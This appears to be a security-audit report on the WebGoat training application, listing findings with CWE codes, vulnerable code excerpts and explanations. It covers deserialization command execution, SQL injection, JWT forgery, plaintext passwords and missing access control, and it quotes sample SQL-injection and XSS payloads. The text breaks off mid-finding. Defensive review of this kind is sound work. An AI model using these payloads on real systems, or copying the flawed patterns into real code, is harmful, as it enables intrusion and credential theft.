
## .github/workflows/build.yml



_No vulnerabilities found._

## .github/workflows/release.yml



### [HIGH] Command injection via untrusted tag name in GitHub Actions shell
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref_name }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
        - name: Build with Maven
          run: |
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The workflow is triggered by a `push` event on tags matching `v*`, and `github.ref_name` is interpolated directly into shell commands without quoting or sanitization. If an attacker can create or push a malicious tag name containing shell metacharacters or command substitution payloads, the injected content is executed by the runner. This can run arbitrary commands in the release job with access to `GITHUB_TOKEN` and `secrets.DOCKERHUB_TOKEN`, allowing secret exfiltration, malicious release creation, or pushing malicious Docker images.

## Dockerfile



No vulnerabilities found.

## pom.xml



### [CRITICAL] Vulnerable dependency enabling insecure deserialization (XStream)
- **File**: `pom.xml:112`
- **CWE**: CWE-1395
- **Evidence**:
```
      <xstream.version>1.4.5</xstream.version>
```
- **Explanation**: This version is applied to `com.thoughtworks.xstream:xstream` in dependency management (lines 145-149) and included as a direct dependency (lines 333-336). XStream 1.4.5 is affected by multiple unsafe deserialization / remote code execution issues; if any code path deserializes attacker-supplied XML or objects with XStream, an attacker can execute arbitrary code on the server. The dependency is packaged into the application, so exposure of such a code path leads to remote code execution.

### [HIGH] Vulnerable dependency in JWT parser (JJWT)
- **File**: `pom.xml:80`
- **CWE**: CWE-1395
- **Evidence**:
```
      <jjwt.version>0.9.1</jjwt.version>
```
- **Explanation**: This version is applied to `io.jsonwebtoken:jjwt` in dependency management (lines 160-164) and included as a direct dependency (lines 345-348). JJWT 0.9.1 has published vulnerabilities affecting JWT parsing, including denial-of-service and authentication-bypass issues; if the application parses attacker-controlled JWTs, an attacker may crash the service or forge/bypass token validation.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java



### [CRITICAL] Insecure deserialization leading to OS command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```
  private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();

    // do something with the data
    log.info("restoring task: {}", taskName);
    log.info("restoring time: {}", requestedExecutionTime);

    if (requestedExecutionTime != null
        && (requestedExecutionTime.isBefore(LocalDateTime.now().minusMinutes(10))
            || requestedExecutionTime.isAfter(LocalDateTime.now()))) {
      // do nothing is the time is not within 10 minutes after the object has been created
      log.debug(this.toString());
      throw new IllegalArgumentException("outdated");
    }

    // condition is here to prevent you from destroying the goat altogether
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
        BufferedReader in = new BufferedReader(new InputStreamReader(p.getInputStream()));
        String line = null;
        while ((line = in.readLine()) != null) {
          log.info(line);
        }
      } catch (IOException e) {
        log.error("IO Exception", e);
      }
    }
  }
```
- **Explanation**: The class implements `Serializable` and defines `readObject`, which automatically executes OS commands via `Runtime.getRuntime().exec(taskAction)` whenever an attacker-controlled serialized object is deserialized. The `taskAction` and `requestedExecutionTime` fields are attacker-controlled during deserialization, and the `startsWith("sleep")`/`startsWith("ping")` plus length checks are insufficient to prevent OS command execution. An attacker can craft a serialized `VulnerableTaskHolder` with a valid timestamp (or `null` to bypass the time check) and a malicious `taskAction`, causing the application to execute OS commands during deserialization.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java



### [MEDIUM] Path traversal / arbitrary classpath resource read in template resolver
- **File**: `src/main/java/org/owasp/webgoat/container/MvcConfiguration.java:86`
- **CWE**: CWE-22
- **Evidence**:
```
              try (var is =
                  resourceLoader.getResource("classpath:" + resourceName).getInputStream()) {
                return new StringTemplateResource(
                    new String(is.readAllBytes(), StandardCharsets.UTF_8));
```
- **Explanation**: The resolver builds a Spring resource URI by concatenating the template/resource name with `classpath:` and does not restrict `resourceName` to the lesson template namespace or normalize/validate it. If a view name or fragment name can be influenced by a request, an attacker can supply traversal or alternate classpath paths to cause this resolver to read arbitrary classpath resources and return their contents as a Thymeleaf template, leading to disclosure of configuration files and embedded secrets.

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java



### [CRITICAL] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```
  @Bean
  public NoOpPasswordEncoder passwordEncoder() {
    return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
  }
```
- **Explanation**: Spring Security uses this `PasswordEncoder` bean to encode and verify user passwords. `NoOpPasswordEncoder` performs no hashing, so passwords are effectively stored and compared in plaintext. If the user store, logs, backups, or application errors are exposed, all user credentials are disclosed directly, enabling account takeover.

### [HIGH] Cross-Site Request Forgery protection disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
      .csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is globally disabled. Because the application uses session-based authentication, an attacker can trick an authenticated user into submitting state-changing requests, such as modifying account data, sending mail, or invoking application endpoints, without the user's consent.

### [MEDIUM] Spring Security headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693
- **Evidence**:
```
      .headers(headers -> headers.disable())
```
- **Explanation**: Disabling Spring Security's header configuration removes default protections such as `X-Frame-Options`, `X-Content-Type-Options`, HSTS, `Referrer-Policy`, and cache-control headers. This increases exposure to clickjacking, MIME-type sniffing attacks, caching of sensitive pages, and protocol downgrade or mixed-content risks.

### [MEDIUM] Actuator management endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-284
- **Evidence**:
```
                  auth.requestMatchers(
                          "/favicon.ico",
                          "/css/**",
                          "/images/**",
                          "/js/**",
                          "/fonts/**",
                          "/plugins/**",
                          "/proxy.pac",
                          "/registration",
                          "/register.mvc",
                          "/actuator/**")
                      .permitAll()
```
- **Explanation**: All Spring Boot Actuator endpoints under `/actuator/**` are publicly accessible. Depending on enabled and exposed endpoints, unauthenticated attackers may access operational information such as health, metrics, environment, configuration, heap dumps, thread dumps, or shutdown endpoints, leading to sensitive information disclosure or denial of service.

### [MEDIUM] Unauthenticated mail delivery endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:50`
- **CWE**: CWE-306
- **Evidence**:
```
                    .requestMatchers(HttpMethod.POST, "/mail")
                    .permitAll()
```
- **Explanation**: The mail delivery endpoint is publicly accessible for `POST` requests. An unauthenticated attacker can send messages to user mailboxes if the endpoint accepts recipient and message content, enabling phishing, spam, mailbox poisoning, and social-engineering attacks against authenticated users.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java



### [HIGH] Missing authorization on destructive mailbox endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862
- **Evidence**:
```
  @DeleteMapping("/mail")
  @ResponseStatus(HttpStatus.ACCEPTED)
  public void deleteAllMail() {
    mailboxRepository.deleteAll();
  }
```
- **Explanation**: The endpoint deletes every email in the repository without binding the operation to the authenticated user or requiring an administrative role. Any caller who can reach `/mail` via DELETE, or any authenticated user if global authentication is enforced, can wipe all mailboxes, causing cross-user data loss and breaking lesson state.

### [MEDIUM] Missing authorization on email creation endpoint
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-862
- **Evidence**:
```
  @PostMapping("/mail")
  @ResponseStatus(HttpStatus.CREATED)
  public void sendEmail(@RequestBody Email email) {
    // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
    // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
  }
```
- **Explanation**: The endpoint accepts a complete `Email` object from the request and persists it without deriving the recipient or sender from the authenticated principal. A caller can set `recipient` to another user and inject arbitrary mail into that user's mailbox, enabling spoofing/phishing-style abuse of the lesson mailbox.

## src/main/java/org/owasp/webgoat/container/users/UserService.java



### [CRITICAL] SQL Injection via User-Controlled Schema Name
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```
    jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL SQL statement. If an attacker can control the username supplied to `addUser`, they can include double quotes or SQL terminators to break out of the quoted identifier and inject additional SQL. Because `JdbcTemplate.execute` sends the constructed string to the database, this can allow arbitrary SQL execution, such as creating, dropping, or altering database objects, or potentially executing database-level commands depending on the database engine and privileges.

### [HIGH] Plaintext Password Storage
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-257
- **Evidence**:
```
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: `resetPassword` persists the supplied `newPassword` without hashing or encoding. The surrounding code comment confirms the password is stored as-is because `NoOpPasswordEncoder` is used. If the database, backups, or application logs are exposed, user credentials are immediately readable, enabling account takeover and credential reuse.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java



### [CRITICAL] Authentication Bypass via Missing Security Question Key Validation
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287
- **Evidence**:
```
  public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
    // short circuit if no questions are submitted
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
  }
```
- **Explanation**: The method only rejects answers when a required key is present and incorrect. It never verifies that `secQuestion0` and `secQuestion1` are actually present. An attacker can submit any two unrelated key/value pairs, causing the size check to pass while both `containsKey` checks are skipped, resulting in a `true` return value. This bypasses account verification without knowing the expected answers. Additionally, the method ignores the supplied `userId` and always checks the hardcoded `verifyUserId`, which can allow verification of arbitrary user identifiers once the bypass is achieved, leading to unauthorized access or account takeover.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java



### [HIGH] SQL Injection in Authentication Query
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43`
- **CWE**: CWE-89
- **Evidence**:
```
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
        ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: The `password_login` request parameter is concatenated directly into the SQL query before execution. Although `username_login` is constrained to `"Larry"`, the password field remains attacker-controlled. An attacker can submit a payload such as `anything' OR '1'='1` in `password_login`, causing the query to evaluate as true and return a row. This allows authentication bypass and disclosure of the lesson flag, and may enable further blind SQL injection to extract additional database contents.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java



### [MEDIUM] Weak RSA public exponent selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-327
- **Evidence**:
```
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
keyPairGenerator.initialize(kpgSpec);
```
- **Explanation**: The RSA public exponent is randomly chosen from small Fermat primes, including 3, 5, 17, and 257. Small RSA public exponents are considered weak and can enable attacks such as Coppersmith-style plaintext recovery or broadcast attacks, especially when RSA is used with weak or textbook-style padding. Using a fixed, modern public exponent such as 65537 would avoid this weakness.

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java



### [HIGH] Use of MD5 for cryptographic hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- Explanation: The endpoint exposes an MD5 hash of a secret. MD5 is cryptographically broken and extremely fast to brute force, especially against low-entropy secrets; an attacker can recover the secret from the exposed hash and submit it to `/crypto/hashing` to bypass the assignment/validation. If these secrets are used as credentials, impact is credential compromise.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java



### [HIGH] Exposure of Private Key via Sensitive Endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java:39`
- **CWE**: CWE-312
- **Evidence**:
```
  @RequestMapping(path = "/crypto/signing/getprivate", produces = MediaType.TEXT_HTML_VALUE)
  @ResponseBody
  public String getPrivateKey(HttpServletRequest request)
      throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {

    String privateKey = (String) request.getSession().getAttribute("privateKeyString");
    if (privateKey == null) {
      KeyPair keyPair = CryptoUtil.generateKeyPair();
      privateKey = CryptoUtil.getPrivateKeyInPEM(keyPair);
      request.getSession().setAttribute("privateKeyString", privateKey);
      request.getSession().setAttribute("keyPair", keyPair);
    }
    return privateKey;
  }
```
- **Explanation**: The endpoint returns the RSA private key directly to the client in cleartext and stores it in the HTTP session. An attacker who can access this endpoint, steal the session, or intercept the response can obtain the private key, enabling impersonation, decryption of protected data, or forging signatures associated with that key. Private keys should never be exposed to the client; only public key material or server-side signing operations should be exposed.

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java



### [CRITICAL] Insecure Deserialization
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:45`
- **CWE**: CWE-502
- **Evidence**:
```
      try (ObjectInputStream ois =
          new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
        before = System.currentTimeMillis();
        Object o = ois.readObject();
```
- **Explanation**: The endpoint accepts a user-supplied `token`, base64-decodes it, and passes the bytes directly to `ObjectInputStream.readObject()` without any deserialization filtering, allow-listing, or integrity check. The `instanceof VulnerableTaskHolder` check is performed only after deserialization has already occurred, so attacker-controlled serialized data is processed by the JVM first. If exploitable gadget classes are present on the classpath, a crafted serialized object can trigger arbitrary code execution, file access, or other malicious behavior during `readObject()`. The subsequent delay checks do not mitigate the vulnerability because the unsafe deserialization has already happened.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java



### [HIGH] Predictable Session Identifier Leading to Session Hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25`
- **CWE**: CWE-330
- **Evidence**:
```
  private static long id = new Random().nextLong() & Long.MAX_VALUE;
  protected static final int MAX_SESSIONS = 50;

  private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
  private static final Supplier<String> GENERATE_SESSION_ID =
      () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session identifiers are generated using a non-cryptographic `Random` seed followed by a sequentially incremented counter and a millisecond timestamp. After an attacker obtains one valid session identifier (for example, from their own login), the current counter value and approximate timestamp become known, allowing nearby session identifiers to be predicted or brute-forced. Because only 50 sessions are retained and identifiers are generated sequentially, the search space for active authenticated sessions is small. The `authenticate()` method trusts any identifier found in the `sessions` queue and marks it as authenticated, so a successfully guessed session identifier can be used to hijack another user’s session and bypass authentication.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java



### [HIGH] Insecure Direct Object Reference / Missing Authorization
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40`
- **CWE**: CWE-639
- **Evidence**:
```
    @PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
    @ResponseBody
    public AttackResult completed(
        @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    UserProfile currentUserProfile = new UserProfile(userId);
    if (userSubmittedProfile.getUserId() != null
        && !userSubmittedProfile.getUserId().equals(authUserId)) {
      currentUserProfile.setColor(userSubmittedProfile.getColor());
      currentUserProfile.setRole(userSubmittedProfile.getRole());
      userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint accepts an arbitrary `userId` from the URL and updates the corresponding profile using attacker-controlled values from the request body, without verifying that the authenticated user (`authUserId`) is authorized to modify that target profile. An attacker can send a PUT request to `/IDOR/profile/<victim-userId>` with a JSON body containing `color` and `role`, causing the application to apply changes to another user's profile. If `role` is used for authorization, this also enables privilege escalation.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java



### [HIGH] Insecure Direct Object Reference (IDOR) / Broken Access Control
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43`
- **CWE**: CWE-639
- **Evidence**:
```
  public AttackResult completed(@PathVariable("userId") String userId) {

    Object obj = userSessionData.getValue("idor-authenticated-as");
    if (obj != null && obj.equals("tom")) {
      // going to use session auth to view this one
      String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
      if (userId != null && !userId.equals(authUserId)) {
        // on the right track
        UserProfile requestedProfile = new UserProfile(userId);
        // secure code would ensure there was a horizontal access control check prior to dishing up
        // the requested profile
        if (requestedProfile.getUserId() != null
            && requestedProfile.getUserId().equals("2342388")) {
          return success(this)
              .feedback("idor.view.profile.success")
              .output(requestedProfile.profileToMap().toString())
              .build();
```
- **Explanation**: The endpoint accepts a user-controlled `userId` path parameter and returns another user's profile data without verifying that the authenticated user is authorized to access that specific profile. It only checks that the caller is authenticated as `tom` and that the requested `userId` is not the authenticated user's own ID. An attacker authenticated as `tom` can request `/IDOR/profile/2342388` and retrieve the profile associated with that user ID, resulting in unauthorized disclosure of another user's profile information.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java



### [CRITICAL] Hard-coded cryptographic key for JWT signing
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:46`
- **CWE**: CWE-321
- **Evidence**:
```
  private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The JWT HMAC signing key is hard-coded in source code. Anyone who can read the source, decompile the application, or otherwise obtain the key can forge valid JWTs for any user. In this endpoint, that allows forging a token for `Tom` and bypassing the `checkout` authorization check, and it can also be used to obtain refresh tokens or impersonate users in other JWT-based flows.

### [HIGH] Hard-coded login password
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
```
- **Explanation**: The password used to authenticate `Jerry` is hard-coded and publicly visible in the source code. An attacker can use this credential to log in through `/JWT/refresh/login`, obtain a valid access token and refresh token, and then use those tokens to access protected endpoints.

### [CRITICAL] JWT algorithm "none" authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:95`
- **CWE**: CWE-347
- **Evidence**:
```
        Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
        Claims claims = (Claims) jwt.getBody();
        String user = (String) claims.get("user");
        if ("Tom".equals(user)) {
          if ("none".equals(jwt.getHeader().get("alg"))) {
            return ok(success(this).feedback("jwt-refresh-alg-none").build());
          }
          return ok(success(this).build());
        }
```
- **Explanation**: The endpoint explicitly accepts a JWT whose header contains `alg: none` and whose claims contain `user: Tom`. If the JWT parser accepts an unsigned token, an attacker can send an unsigned JWT with `alg: none` and `user: Tom` in the `Authorization` header, bypassing signature verification and authenticating as `Tom`. This is a JWT signature verification bypass and can lead to unauthorized access to protected functionality.

### [MEDIUM] Refresh token not bound to user and lacks expiration
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:131`
- **CWE**: CWE-287
- **Evidence**:
```
        user = (String) jwt.getBody().get("user");
        refreshToken = (String) json.get("refresh_token");
      } catch (ExpiredJwtException e) {
        user = (String) e.getClaims().get("user");
        refreshToken = (String) json.get("refresh_token");
      }

      if (user == null || refreshToken == null) {
        return ResponseEntity.status(HttpStatus.UNAUTHORIZED).build();
      } else if (validRefreshTokens.contains(refreshToken)) {
        validRefreshTokens.remove(refreshToken);
        return ok(createNewTokens(user));
```
- **Explanation**: The server only checks whether the submitted refresh token exists in a global list; it does not bind the refresh token to the user from the JWT, and refresh tokens are never expired. An attacker who obtains a valid refresh token can use it with an expired JWT for another user to obtain a new access token for that user. Combined with the hard-coded JWT signing key, this allows an attacker to forge or reuse expired tokens and maintain long-lived impersonation of other users.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java



### [CRITICAL] Hardcoded weak JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34`
- **CWE**: CWE-798
- **Evidence**:
```
  public static final String[] SECRETS = {
    "victory", "business", "available", "shipping", "washington"
  };
  public static final String JWT_SECRET =
      TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The JWT signing and verification key is derived from a hardcoded list of short dictionary words. An attacker can request a valid token from `/JWT/secret/gettoken` and brute-force the HS256 secret offline against the small key space, or directly recover it from the source. With the secret, the attacker can forge a JWT containing all expected claims and set `username` to `WebGoat`, causing `/JWT/secret` to return success and bypass the intended authentication/authorization check.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java



### [CRITICAL] Hardcoded JWT signing key
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-321
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The HMAC signing key is hardcoded in source code and derived from a weak, easily guessable password. Anyone with access to the source code, or an attacker who brute-forces the weak key from a token, can forge JWTs. This allows full bypass of authentication and authorization, including setting `admin=true` to invoke `/JWT/votings` reset functionality or impersonating valid users.

### [CRITICAL] JWT signature validation bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:141`
- **CWE**: CWE-347
- **Evidence**:
```
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
```
- **Explanation**: The code uses JJWT’s `parse` method instead of `parseClaimsJws`. `parse` is intended for JWTs that may be unsigned and does not enforce that the token is signed. An attacker can submit an unsigned JWT with `alg:none` and arbitrary claims such as `admin=true` or `user=Tom`. The parser accepts the token, allowing authentication and authorization bypass on endpoints such as `/JWT/votings/{title}` and `/JWT/votings`.

### [HIGH] Authentication bypass via substring user validation
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:111`
- **CWE**: CWE-287
- **Evidence**:
```
if (validUsers.contains(user)) {
```
- **Explanation**: `validUsers` is a single concatenated string, not a collection of valid usernames. `String.contains` performs substring matching, so any substring of `"TomJerrySylvester"` is accepted as a valid user. This includes empty strings and single characters such as `"T"`. An attacker can request `/JWT/votings/login?user=` or `user=T` to receive a valid JWT, then use it to access user-only views and vote endpoints.

### [MEDIUM] JWT cookie missing HttpOnly and Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The JWT authentication cookie is created without setting `HttpOnly`, `Secure`, or `SameSite`. By default, `HttpOnly` and `Secure` are false. This allows the token to be read by JavaScript in the event of XSS and to be transmitted over unencrypted HTTP. Theft of the `access_token` cookie can lead to session hijacking and privilege escalation.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java



### [CRITICAL] SQL injection in JWT signing key lookup via untrusted kid header
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```
                          final String kid = (String) header.get("kid");
                          try (var connection = dataSource.getConnection()) {
                            ResultSet rs =
                                connection
                                    .createStatement()
                                    .executeQuery(
                                        "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value is taken from the JWT header before signature verification and concatenated directly into a SQL query. An attacker can submit a crafted JWT with a malicious `kid` to execute arbitrary SQL. This can be used to extract JWT signing keys, return an attacker-controlled key, and then forge a valid signed JWT with `username=Tom` to bypass the assignment check, or to read/modify database data.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java



### [HIGH] Sensitive Password Logged in Application Logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31`
- **CWE**: CWE-532
- **Evidence**:
```
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The application logs the admin password using Base64 encoding. Base64 is an encoding scheme, not encryption, so an attacker who can read application logs, log aggregation systems, backups, or monitoring outputs can easily decode the value and recover the password. Because this password is used for authentication, compromise of logs can lead to unauthorized access to the protected functionality.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java



### [HIGH] Reflected Cross-Site Scripting (XSS) via Unsanitized Username Output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:23`
- **CWE**: CWE-79
- **Evidence**:
```
  public AttackResult completed(@RequestParam String username, @RequestParam String password) {
    if (Strings.isEmpty(username)) {
      return failed(this).output(username).build();
    }
    username = username.replace("\n", "<br/>");
    if (username.contains("<p>") || username.contains("<div>")) {
      return failed(this).output("Try to think of something simple ").build();
    }
    if (username.indexOf("<br/>") < username.indexOf("admin")) {
      return success(this).output(username).build();
    }
    return failed(this).output(username).build();
  }
```
- **Explanation**: The `username` parameter is attacker-controlled and is returned in the `output` field without HTML encoding or sufficient sanitization. The code intentionally produces HTML markup (`<br/>`) and only blacklists `<p>` and `<div>`, leaving other dangerous HTML/JavaScript constructs possible. An attacker can submit a username such as `<img src=x onerror=alert(1)>` or `<br/><img src=x onerror=alert(document.cookie)>admin`; the server returns the payload in the response, and if the WebGoat lesson UI renders the `output` value as HTML, the injected script executes in the victim’s browser. This can lead to session token theft, account takeover, phishing, or arbitrary actions performed as the victim.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java



### [MEDIUM] Weak password hashing with static salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31`
- **CWE**: CWE-916
- **Evidence**:
```
  protected String genUserHash(String username, String password, String passwordSalt)
      throws Exception {
    MessageDigest md = MessageDigest.getInstance("SHA-256");
    // salting is good, but static & too predictable ... short too for a salt
    String salted = password + passwordSalt + username;
    // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
    byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
    return Base64.getEncoder().encodeToString(hash);
  }
```
- **Explanation**: Password hashes are generated using a single iteration of SHA-256 with a static, predictable salt. This is not a suitable password hashing scheme: SHA-256 is intentionally fast, and static salts enable precomputed tables and efficient GPU-accelerated brute-force attacks. If the resulting hashes are exposed or stored, an attacker can recover user passwords offline, leading to credential compromise.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java



No vulnerabilities found.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java



### [HIGH] Broken Access Control on User Listing Endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:33`
- **CWE**: CWE-862
- **Evidence**:
```
  @GetMapping(path = {"access-control/users"})
  public ModelAndView listUsers() {

    ModelAndView model = new ModelAndView();
    model.setViewName("list_users");
    List<User> allUsers = userRepository.findAllUsers();
    model.addObject("numUsers", allUsers.size());
    // add display user objects in place of direct users
    List<DisplayUser> displayUsers = new ArrayList<>();
    for (User user : allUsers) {
      displayUsers.add(new DisplayUser(user, PASSWORD_SALT_SIMPLE));
    }
    model.addObject("allUsers", displayUsers);

    return model;
  }

  @GetMapping(
      path = {"access-control/users"},
      consumes = "application/json")
  @ResponseBody
  public ResponseEntity<List<DisplayUser>> usersService() {
    return ResponseEntity.ok(
        userRepository.findAllUsers().stream()
            .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
            .collect(Collectors.toList()));
  }
```
- **Explanation**: The handlers return all user records without performing any authorization check. Any caller that can reach the endpoint can retrieve the full user list, and if `DisplayUser` exposes password-related fields, this can lead to credential exposure or offline cracking.

### [CRITICAL] Broken Access Control in User Creation Endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76`
- **CWE**: CWE-862
- **Evidence**:
```
  @PostMapping(
      path = {"access-control/users", "access-control/users-admin-fix"},
      consumes = "application/json",
      produces = "application/json")
  @ResponseBody
  public User addUser(@RequestBody User newUser) {
    try {
      userRepository.save(newUser);
      return newUser;
